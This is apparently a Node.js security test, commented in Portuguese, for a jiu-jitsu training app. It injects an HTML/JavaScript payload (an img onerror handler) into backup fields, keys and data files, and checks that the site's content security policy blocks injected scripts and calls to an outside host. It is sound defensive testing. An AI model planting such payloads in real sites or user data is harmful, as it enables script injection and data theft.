// Ataca o app de propósito, num navegador sem janela, e reprova se algo passar:
//   1. progresso com código dentro (backup importado ou conta invadida), campo por campo;
//   2. progresso estragado: tem que ser recusado ou aberto sem travar o app;
//   3. código dentro dos textos da base (título de vídeo, resposta de IA na curadoria);
//   4. a política de segurança do site (firebase.json): nenhuma tela pode precisar do que ela proíbe, e ela tem que barrar código injetado.
// As três primeiras rodam sem a política, para o furo aparecer. Uso: node tools/atacar.mjs
// node tools/atacar.mjs --provar   desliga uma defesa por vez e exige que o ataque passe: prova que este teste enxerga.
import { availableParallelism } from 'node:os';
import { abrirNavegador, rotas } from './navegador.mjs';

const espera = (ms) => new Promise((r) => { setTimeout(r, ms); }), carga = (onde) => `"'></script><img src=q onerror="__furo('${onde}')"><b x='`;
const VIGIA = `window.__furos = new Set(); window.__furo = (x) => __furos.add(x + ' em ' + location.hash); window.__csp = new Set();
  document.addEventListener('securitypolicyviolation', (e) => __csp.add(e.effectiveDirective + ' ' + String(e.blockedURI).slice(0, 80) + ' em ' + location.hash));`;
const PROVAR = process.argv.includes('--provar');
/** Tira uma defesa do app na hora de servir (só com --provar). */
const semDefesa = (arquivo, de, para) => (a, d) => { if (!a.replaceAll('\\', '/').endsWith(arquivo)) return d; const t = String(d); if (!t.includes(de)) throw Error('defesa não encontrada: ' + arquivo); return Buffer.from(t.replace(de, para)); };
const falhas = [], R = rotas(), hoje = new Intl.DateTimeFormat('en-CA', { timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone }).format(new Date()), iso = new Date().toISOString(), ts = Date.now();

/** Um progresso com todo tipo de registro. */
export const CHEIO = {
  versao: 2, atualizadoEm: iso, criadoEm: iso, trilhaAtual: 'x',
  config: { metaTreinos: 3, metaEstudos: 4, metaMobilidade: 1, mobilidadeDesde: hoje, tema: 'auto', foco: 'todas', jogoPessoal: [{ id: 1, pai: 0, tecnicaId: 'S04' }], exame: { data: `${+hoje.slice(0, 4) + 1}-12-31`, em: iso } },
  treinos: [{ id: 't1', data: hoje, ts, tecnicaIds: ['S04'], tipos: ['aula', 'rola'], kimono: 'gi', intensidade: 'media', duracaoMin: 60, funcionouRola: 'a', funcionou: 'b', naoFuncionou: 'c', naoFuncionouIds: ['S01'], duvidas: 'd', dor: 'sim', dorLocal: 'joelho', criadoEm: iso,
    placar: { inicio: 'baixo', eu: [{ resultado: 'finalizacao', tecnicaId: 'S04' }], sofri: [{ resultado: 'finalizacao', tecnicaId: 'S01' }] }, plano: { tecnicaId: 'S04', testou: 'sim', funcionou: 'sim' }, regra: { id: 'x', descobriu: 'e' }, missoes: [{ id: 'm', tipo: 'x', motivo: 'f', feito: 1 }],
    rolas: { faixas: ['azul'], detalhes: [{ apelido: 'zé', eventos: [{ tipo: 'x', tecnicaId: 'S04' }] }], dificuldades: [], tentativas: [{ tecnicaId: 'S04', total: 2 }] } }],
  analises: [{ id: 'a1', data: hoje, ts, tecnicaId: 'S04', acertos: 5, total: 5, aprovada: true, erradas: ['S04-1'], perguntas: ['S04-1'], modo: 'livre' }],
  progresso: { S04: { tentativas: 2, aprovacoes: 1, acertos: 5, perguntas: 5, revisao: { etapa: 1, proxima: hoje }, dominada: false, ultima: hoje }, S01: { tentativas: 3, aprovacoes: 3, acertos: 15, perguntas: 15, revisao: null, dominada: true, dominadaEm: hoje } },
  sequencia: { nivel: 0, progresso: 1, completasNoNivel: 1, totalCompletas: 1 }, mobilidade: { nivel: 1, sessoes: [{ id: 'm1', data: hoje, nivel: 1, feitos: 3, total: 5, minutos: 10 }] },
  planos: { [hoje]: { tecnicaId: 'S04' } }, pesos: [{ id: 'p', data: hoje, kg: 80, peso: 80 }], conquistas: { 'analises-10': hoje }, videosCustom: { S04: 'aaaaaaaaaaa' },
  trechos: { aaaaaaaaaaa: [{ id: 'tr', inicio_seg: 1, fim_seg: 9, tecnicaId: 'S04', nota: 'n', etapa: 'passos', editadoEm: iso }] }, perfil: { faixa: 'azul', estilo: 'guarda', guardas: ['fechada'], editadoEm: iso },
  caderno: [{ id: 'c1', data: hoje, texto: 'nota', tecnicaIds: ['S04'], treinoId: 't1', criadoEm: iso, editadoEm: iso }],
  alem: { dias: { [hoje]: { em: iso, sono: 2 } }, habito: { id: 'agua', em: iso }, planos: { lista: [{ se: 'x', entao: 'y' }], em: iso } },
  jogos: { partidas: [{ id: 'p1', ts, data: hoje, rival: 'r', venceu: true, pontos: [1], erros: [] }], baralho: { ids: ['S04'], editadoEm: iso }, principios: { [hoje]: { acertos: 1, em: iso } }, consertos: { c1: { resultado: 'viu', em: iso } }, leitura: { l1: { resultado: 'errou', em: iso } }, simulados: [{ id: 's1', ts, data: hoje, itens: [{ id: 'S04', r: 'travei' }, { id: 'S01', r: 'travou', escrita: true, passos: [2, 5] }] }], domino: { recorde: 3, data: hoje, em: iso } },
  simulacoes: [{ id: 'z1', ts, data: hoje, estilo: 'pressao', nivel: 1, acertos: 2, total: 3, tecnicaId: 'S04' }], cadeia: { partidas: [{ id: 'k1', ts, data: hoje, inicio: 'S04', acertos: 1, elos: [{ de: 'S04', certa: 'S01', escolhida: 'S01' }] }] },
  defesasFaltando: { S01: 2 }, videosFalhos: { aaaaaaaaaaa: { data: iso, vezes: 1, tecnicaId: 'S04', codigo: 100 } }, pausas: { '2026-12-21': { motivo: 'viagem', ativa: true, editadoEm: iso } }, excluidos: { x1: iso }, novidadesVistas: { S04: iso },
  analisesArquivadas: { anos: { 2025: { ids: 'a9', dias: { '2025-12-20': ['S04', 1, 1] }, tecnicas: { S04: [1, 1] } } }, tecnicas: { S04: { ts, erradas: ['S04-1'], vistas: ['S04-1'] } } },
};
const folhas = (x, p = []) => Object.entries(x).flatMap(([k, v]) => (v && typeof v === 'object' && Object.keys(v).length ? folhas(v, [...p, k]) : [[...p, k]]));
const com = (caminho, valor, e) => { let o = e; for (const k of caminho.slice(0, -1)) o = o[k]; o[caminho.at(-1)] = typeof valor === 'function' ? valor(o[caminho.at(-1)]) : valor; return e; };

const abrir = async (opcoes = {}) => {
  const n = await abrirNavegador(opcoes);
  await n.enviar('Network.setBypassServiceWorker', { bypass: true });
  await n.enviar('Page.addScriptToEvaluateOnNewDocument', { source: VIGIA });
  const inicio = async () => { await n.enviar('Page.navigate', { url: `${n.origem}/?${Math.random()}#/hoje` }); return n.ate(`document.querySelector('main h2')`); };
  if (!await inicio()) throw Error('O app não abriu.');
  /** Importa como o aluno importaria. Devolve '' ou o motivo da recusa. */
  const importar = (e) => n.js(`import('/js/nucleo/estado.js').then((E) => { try { E.importar(${JSON.stringify(JSON.stringify(e))}); return ''; } catch (x) { return x.message + (x.cause ? ' · ' + x.cause.stack.split('\\n').slice(0, 3).join(' ') : ''); } })`);
  const passear = (lista = R, ms = 30) => n.js(`(async () => { const z = (t) => new Promise((r) => setTimeout(r, t));
    for (const h of ${JSON.stringify(lista)}) { location.hash = '#/x'; await z(0); location.hash = h; await z(${ms});
      for (const b of [...document.querySelectorAll('main summary, [data-editar], [data-video]')].slice(0, 6)) { try { b.click(); } catch {} } await z(${ms}); const f = document.getElementById('folha'); if (f?.open) f.close(); } await z(300); return 1; })()`);
  return { ...n, inicio, importar, passear, furos: () => n.js('[...__furos]') };
};
const tentar = async (nome, opcoes, fn, sabotagem) => {
  if (PROVAR) {
    const antes = falhas.length, normal = opcoes.trocar ?? ((_, d) => d), n = await abrir({ ...opcoes, trocar: (a, d) => sabotagem.trocar?.(a, normal(a, d)) ?? normal(a, d), cabecalhos: opcoes.cabecalhos && !sabotagem.semPolitica });
    try { await fn(n); } catch (e) { falhas.push(e.message); } finally { await n.fechar(); }
    const vistas = falhas.splice(antes);
    if (!vistas.length) falhas.push(`${nome}: sem a defesa, o teste não viu nada`);
    console.log(`${nome}: sem a defesa, ${vistas.length} falha(s) vistas. Ex.: ${(vistas[0] ?? '').slice(0, 110)}`);
    return;
  } const n = await abrir(opcoes); try { await fn(n); } catch (e) { falhas.push(`${nome}: ${e.message}`); } finally { await n.fechar(); } console.log(`${nome}: ${falhas.length ? falhas.length + ' falha(s) até aqui' : 'nada passou'}`); };

if (process.argv[1]?.endsWith('atacar.mjs')) {
  // Cada parte usa o seu navegador: em computador com folga, as quatro rodam juntas. Provando as defesas, uma por vez.
  const juntas = [], fase = (...a) => { const p = tentar(...a); if (PROVAR || availableParallelism() < 8) return p; juntas.push(p); return null; };
  await fase('Código dentro do progresso', {}, async (n) => {
    const todas = folhas(CHEIO).filter((c) => !['versao', 'criadoEm', 'atualizadoEm'].includes(c[0])), VOLTAS = 7;
    // Cada volta envenena uma parte: se tudo fosse junto, um registro recusado esconderia os outros campos dele.
    for (let v = PROVAR ? VOLTAS - 1 : 0; v <= VOLTAS; v++) {
      const e = structuredClone(CHEIO);
      for (const [i, c] of todas.entries()) if (v === VOLTAS || i % VOLTAS === v) com(c, (x) => (typeof x === 'string' && v % 2 ? x : '') + carga(c.join('.')), e);
      const recusa = await n.importar(e);
      if (recusa) falhas.push(`progresso com código: importação falhou (${recusa})`);
      await n.passear();
    }
    // Nomes de campo também vêm do arquivo.
    await n.importar({ ...CHEIO, progresso: { [carga('chave progresso')]: CHEIO.progresso.S04 }, planos: { [carga('chave plano')]: { tecnicaId: 'S04' } }, conquistas: { [carga('chave conquista')]: hoje }, trechos: { [carga('chave trecho')]: CHEIO.trechos.aaaaaaaaaaa }, defesasFaltando: { [carga('chave defesa')]: 2 }, videosFalhos: { [carga('chave falho')]: CHEIO.videosFalhos.aaaaaaaaaaa } });
    await n.passear();
    for (const f of await n.furos()) falhas.push(`progresso: código rodou por ${f}`);
    console.log(`  ${todas.length} campos envenenados em ${R.length} telas`);
  }, { trocar: semDefesa('nucleo/limpar.js', 'export function limparEstado(salvo, modelo) {', 'export function limparEstado(salvo, modelo) { return salvo;') });

  await fase('Progresso estragado', {}, async (n) => {
    const TELAS = ['#/hoje', '#/calendario', '#/progresso', '#/estudar', '#/jogar', '#/caderno', '#/cadeia', '#/mobilidade', '#/alem'];
    let casos = 0;
    const DENTRO = [['versao', -5], ['versao', true], ['versao', []], ['pesos', [{ data: hoje, kg: 'x' }, { data: 'x', kg: 80 }]], ['config', { ...CHEIO.config, foco: 'x', jogoPessoal: 5, exame: 'x' }], ['treinos', [{ ...CHEIO.treinos[0], duvidas: 5, funcionou: { a: 1 }, placar: 5, rolas: 'x', missoes: 5, regra: 5 }]], ['pausas', { x: 5, '2026-12-21': 'y' }]];
    for (const [k, ruim] of [...Object.keys(CHEIO).filter((x) => x !== 'versao').flatMap((k) => ['a', 5, null, [null], { a: null }, { [hoje]: null }].map((r) => [k, r])), ...DENTRO]) {
      if (PROVAR && falhas.length) return; // uma falha já prova que o teste enxerga
      const recusa = await n.importar({ ...CHEIO, [k]: ruim }); casos++;
      if (recusa && !/estragado|não parece um backup/.test(recusa)) falhas.push(`${k} = ${JSON.stringify(ruim)}: ${recusa}`);
      const mal = await n.js(`(async () => { const r = [], A = await import('/js/nucleo/armazenamento.js'), antes = JSON.stringify(A.errosRegistrados?.() ?? []);
        for (const h of ${JSON.stringify(TELAS)}) { location.hash = '#/x'; await new Promise((z) => setTimeout(z, 0)); location.hash = h; await new Promise((z) => setTimeout(z, 12)); }
        const e = A.errosRegistrados?.() ?? []; return JSON.stringify(e) === antes ? '' : e.at(-1).msg; })()`);
      if (mal) falhas.push(`${k} = ${JSON.stringify(ruim)}: uma tela quebrou (${mal})`);
      if (!recusa && !await n.inicio()) { falhas.push(`${k} = ${JSON.stringify(ruim)}: o app não abre mais`); await n.js('localStorage.clear()'); await n.inicio(); }
    }
    console.log(`  ${casos} arquivos estragados`);
  }, { trocar: semDefesa('nucleo/limpar.js', 'export function limparEstado(salvo, modelo) {', 'export function limparEstado(salvo, modelo) { return salvo;') });

  const envenenar = (a, d) => {
    if (!/[\\/]public[\\/]data[\\/].*\.json$/.test(a)) return d;
    let n = 0; const nome = a.split(/[\\/]/).pop();
    const andar = (x, k) => (typeof x === 'string' ? (/\s/.test(x) ? x + carga(`${nome} ${k}`) : x) : Array.isArray(x) ? x.map((v) => andar(v, k)) : x && typeof x === 'object' ? Object.fromEntries(Object.entries(x).map(([c, v]) => [c, andar(v, c)])) : x);
    const r = JSON.stringify(andar(JSON.parse(d), '')); n++;
    return Buffer.from(r);
  };
  await fase('Código dentro da base', { trocar: envenenar }, async (n) => {
    await n.importar(CHEIO); await n.passear(R, 60);
    for (const f of await n.furos()) falhas.push(`base: código rodou por ${f}`);
  }, { trocar: semDefesa('nucleo/ui.js', "String(s ?? '').replace(", "String(s ?? '') || ''.replace(") });

  await fase('Política de segurança do site', { cabecalhos: true }, async (n) => {
    await n.importar(CHEIO); await n.passear(R, 120);
    for (const x of await n.js('[...__csp]')) falhas.push(`política: a tela precisa de algo proibido: ${x}`);
    const barrou = await n.js(`(async () => { __csp.clear(); const d = document.createElement('div'); d.innerHTML = '<img src=q onerror="__furo(1)"><iframe src="https://exemplo.com"></iframe>'; document.body.append(d);
      const s = document.createElement('script'); s.textContent = '__furo(2)'; document.body.append(s); await fetch('https://exemplo.com/?dado=1').catch(() => {}); new Image().src = 'https://exemplo.com/?dado=1'; await new Promise((r) => setTimeout(r, 400)); d.remove();
      return { furos: [...__furos], barrados: [...__csp].map((x) => x.split(' ')[0]) }; })()`);
    if (barrou.furos.length) falhas.push('política: código injetado rodou');
    for (const x of ['script-src-attr', 'script-src-elem', 'frame-src', 'connect-src', 'img-src']) if (!barrou.barrados.includes(x)) falhas.push(`política: não barrou ${x}`);
  }, { semPolitica: true });

  await Promise.all(juntas);
  console.log(falhas.length ? `\n${[...new Set(falhas)].slice(0, 60).join('\n')}\n${new Set(falhas).size} falha(s).` : PROVAR ? '\nO teste enxerga: cada defesa desligada foi notada.' : '\nO app resistiu aos ataques.');
  process.exitCode = falhas.length ? 1 : 0;
}
